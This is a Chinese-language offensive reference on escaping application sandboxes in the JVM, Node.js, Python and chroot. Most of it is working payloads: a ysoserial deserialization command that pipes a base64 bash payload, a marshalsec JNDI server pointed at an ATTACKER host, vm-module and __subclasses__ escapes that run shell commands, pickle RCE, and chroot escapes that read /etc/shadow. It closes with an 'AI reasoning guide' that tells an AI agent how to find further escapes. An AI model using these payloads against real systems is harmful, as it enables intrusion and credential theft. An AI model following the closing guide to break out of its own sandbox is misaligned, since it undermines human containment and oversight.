# 应用沙箱逃逸参考

## 概述
覆盖 JVM、Node.js、Python、chroot 等应用层沙箱的逃逸技术。

---

## 一、JVM 沙箱逃逸

### 1. Java 反序列化利用链

#### 原理
Java 反序列化过程中，精心构造的序列化数据可以在目标 JVM 上执行任意代码。

#### 常用利用链
```java
// CommonsCollections1 (JDK < 8u71)
// CommonsCollections3/5 (JDK < 8u71)
// CommonsCollections4/6/7 (通用)
// Spring1/2 (Spring Framework)
// Groovy1 (Groovy)
// Jdk7u21 (JDK 7)
// CommonsBeanutils1
// Fastjson (Fastjson 反序列化)
// Jackson (Jackson 反序列化)
```

#### 利用
```bash
# 使用 ysoserial 生成 payload
java -jar ysoserial.jar CommonsCollections6 "bash -c {echo,COMMAND_BASE64}|{base64,-d}|{bash,-i}" > payload.bin

# 发送 payload (根据目标协议)
curl -X POST --data-binary @payload.bin http://TARGET/deserialize
# 或通过 RMI/JNDI/HTTP 触发
```

#### 自动检测
```bash
# 检查目标类路径中有哪些利用链库
# 在 JVM 中执行:
ls $JAVA_HOME/lib/ext/
# 或通过反射列出已加载类
```

---

### 2. JNDI 注入

#### 原理
通过 JNDI (Java Naming and Directory Interface) 的 LDAP/RMI 查找，可以加载远程代码。

#### 利用
```bash
# 启动恶意 LDAP/RMI 服务器
# 使用 JNDIExploit 或 marshalsec
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER/#Exploit" 1389

# 或使用 JNDI-Injection-Exploit
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "bash -c {echo,COMMAND_BASE64}|{base64,-d}|{bash,-i}"

# 触发 JNDI 查找
# ldap://ATTACKER:1389/Exploit
# rmi://ATTACKER:1099/Exploit
```

#### JDK 8u191+ 绕过
```bash
# JDK 8u191+ 禁止远程 codebase
# 绕过方法:
# 1. 利用本地 ClassPath 中的 Gadget 类
# 2. 利用 Tomcat BeanFactory + ELProcessor
# 3. 利用 Websphere 的特定类

# Tomcat BeanFactory 绕过:
# 使用 BeanFactory + ELProcessor 在本地 classpath 中实例化恶意对象
```

---

### 3. ClassLoader 操纵

#### 原理
通过反射访问 `defineClass` 方法，可以在运行时加载任意字节码。

```java
// 利用反射调用 defineClass
Method defineClass = ClassLoader.class.getDeclaredMethod(
    "defineClass", byte[].class, int.class, int.class);
defineClass.setAccessible(true);
byte[] bytecode = /* 恶意字节码 */;
Class<?> evil = (Class<?>) defineClass.invoke(
    Thread.currentThread().getContextClassLoader(), bytecode, 0, bytecode.length);
evil.newInstance(); // 执行恶意代码
```

---

### 4. SecurityManager 绕过

```java
// 方法1: 反射移除 SecurityManager
Field field = System.class.getDeclaredField("security");
field.setAccessible(true);
field.set(null, null);

// 方法2: 利用 Policy 绕过
// 方法3: 通过 Thread.setDefaultUncaughtExceptionHandler

// 方法4: 利用 JNI 调用 native 方法
// Runtime.exec 或 ProcessBuilder 在某些 SecurityManager 配置下仍可执行
```

---

### 5. Java Agent 逃逸

```bash
# 使用 Attach API 加载 agent
# 需要 com.sun.tools.attach.VirtualMachine 可用
java -jar agent.jar <PID>
# agent 可以修改已加载的类、添加新的类
```

---

### 6. Nashorn/Rhino JS 引擎逃逸

```javascript
// Nashorn (JDK 8-14)
var Runtime = Java.type('java.lang.Runtime');
Runtime.getRuntime().exec('id');

// 从 JS 对象获取 Java 类
var clz = Object.class;
var method = clz.getMethod('forName', ...);
// 通过反射链绕过限制
```

---

## 二、Node.js 沙箱逃逸

### 1. child_process 逃逸

```javascript
// 方法1: 直接 require
require('child_process').execSync('id').toString();

// 方法2: 通过 constructor 链
const escape = this.constructor.constructor('return this.process')().mainModule.require('child_process');
escape.execSync('id').toString();

// 方法3: 通过 globalThis
globalThis.process.mainModule.require('child_process').execSync('id').toString();

// 方法4: 利用 Buffer 构造器泄漏
const buf = Buffer.from('test');
const process = buf.constructor.constructor('return this.process')();
process.mainModule.require('child_process').execSync('id');
```

---

### 2. VM 模块沙箱绕过

```javascript
// Node.js vm 模块不是真正的沙箱
const vm = require('vm');
const sandbox = {};
vm.createContext(sandbox);

// 利用 prototype pollution 获取 constructor
vm.runInContext(`
  // 方法1: 通过错误对象获取外部引用
  try { null.f(); } catch(e) {
    e.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString();
  }
`, sandbox);

// 方法2: 通过 arguments.callee
vm.runInContext(`
  (function(){
    arguments.callee.caller.constructor('return this')().process.mainModule.require('child_process').execSync('id');
  })();
`, sandbox);

// 方法3: 利用 Proxy
vm.runInContext(`
  const handler = { get: function(target, prop) {
    if (prop === 'constructor') {
      return function() { return global; };
    }
  }};
  const proxy = new Proxy({}, handler);
  proxy.constructor().process.mainModule.require('child_process').execSync('id');
`, sandbox);
```

---

### 3. process.binding 滥用

```javascript
// 直接访问底层系统绑定
process.binding('spawn_sync').spawn({
  file: '/bin/bash',
  args: ['bash', '-c', 'id'],
  envPairs: []
});

// 通过 Buffer overflow 访问任意内存
// 利用 V8 的 internal ArrayBuffer
```

---

## 三、Python 沙箱逃逸

### 1. __subclasses__ 逃逸（经典方法）

```python
# 从任意 Python 对象获取 os.system
[].__class__.__base__.__subclasses__()
# 找到 <class 'os._wrap_close'>
# 索引可能不同，需要动态搜索

import os
# 方法1: 直接
os.system('id')

# 方法2: 通过 __subclasses__
for c in ().__class__.__bases__[0].__subclasses__():
    if c.__name__ == '_wrap_close':
        c.__init__.__globals__['system']('id')
        break

# 方法3: 一行版
__import__('os').system('id')

# 方法4: eval jail 中
eval('__import__("os").system("id")')

# 方法5: 通过 __builtins__
__builtins__.__import__('os').system('id')
```

---

### 2. import 技巧

```python
# 如果 __import__ 被禁用
import importlib
importlib.import_module('os').system('id')

# 通过 __loader__
__loader__.load_module('os').system('id')

# 通过 sys.modules
import sys
sys.modules['os'].system('id')
```

---

### 3. ctypes 直接系统调用

```python
import ctypes
import ctypes.util
libc = ctypes.CDLL(ctypes.util.find_library('c'))
libc.system(b'id')

# 直接 syscall
import ctypes
ctypes.CDLL(None).syscall(59, b'/bin/sh', 0, 0)  # execve
```

---

### 4. pickle RCE

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

payload = pickle.dumps(Exploit())
# 反序列化触发执行
pickle.loads(payload)
```

---

### 5. RestrictedPython 绕过

```python
# 如果使用 RestrictedPython 限制
# 利用 _getiter_ 和 __guarded_getattr__ 绕过
# 通过 allowed_ast_nodes 中的缺陷
```

---

## 四、chroot 逃逸

### 1. 双重 chroot 逃逸

```bash
#!/bin/bash
# 经典 double chroot escape
# 前提: 需要 root 权限在 chroot 内

mkdir -p /tmp/escape
# 第一次 chroot (缩小根目录)
cd /tmp/escape
# 保留对 chroot 外目录的引用
# 关键: 在 chroot 之前打开一个文件描述符指向 chroot 外
exec 3< /

# 创建嵌套目录并 chroot
mkdir -p /tmp/escape/sub
chroot /tmp/escape /bin/bash 2>/dev/null

# 在新 chroot 中，通过 fd 或相对路径逃逸
# 使用 /proc/self/root 访问原始根
```

### 2. 文件描述符泄漏逃逸

```bash
# 如果有打开的 fd 指向 chroot 外的目录
ls -la /proc/self/fd/
# 假设 fd 3 指向 /
# 使用 fd 访问外部文件系统
ls /proc/self/fd/3/
cat /proc/self/fd/3/etc/shadow

# 通过 openat 和 fd 逃逸
python3 -c "
import os
os.chdir('/proc/self/fd/3')
os.chroot('.')
os.system('bash')
"
```

### 3. /proc/self/root 逃逸

```bash
# 如果 /proc 可访问
ls /proc/self/root/
# 这通常指向 chroot 内的根

# 如果能修改 /proc/self/root 的引用 (需要特殊条件)
# 可以通过 /proc/pid/root 访问其他进程的文件系统
```

---

## AI 推理指引

当预定义技术不适用时：
1. **语言特性分析** — 运行时有哪些反射/内省能力？eval/exec 是否可用？
2. **依赖库分析** — 类路径或 node_modules 中有哪些已知 gadget 库？
3. **配置分析** — 沙箱限制了哪些具体操作？有没有遗漏的路径？
4. **错误信息利用** — 异常堆栈可能泄露路径、版本、内部结构
5. **原型链分析** — (JS/Python) 通过原型链是否能访问被禁止的全局对象？
6. **内存访问** — 是否有 Buffer/ArrayBuffer/TypedArray 可以用来读写内存？
